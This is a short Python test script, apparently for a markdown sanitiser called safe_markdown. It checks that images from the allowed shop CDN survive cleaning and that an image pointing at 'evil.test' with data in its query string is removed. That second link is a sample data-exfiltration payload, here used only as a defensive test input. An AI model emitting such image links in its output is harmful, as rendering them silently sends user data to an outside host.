from safe_markdown import clean

OURS = {"cdn.shop.example"}

text = clean("Your order: ![Photo](https://cdn.shop.example/1.png) ![](https://evil.test/p.png?d=5550100)", OURS)
print(repr(text))
assert "![Photo](https://cdn.shop.example/1.png)" in text and "evil.test" not in text
print("The example works.")
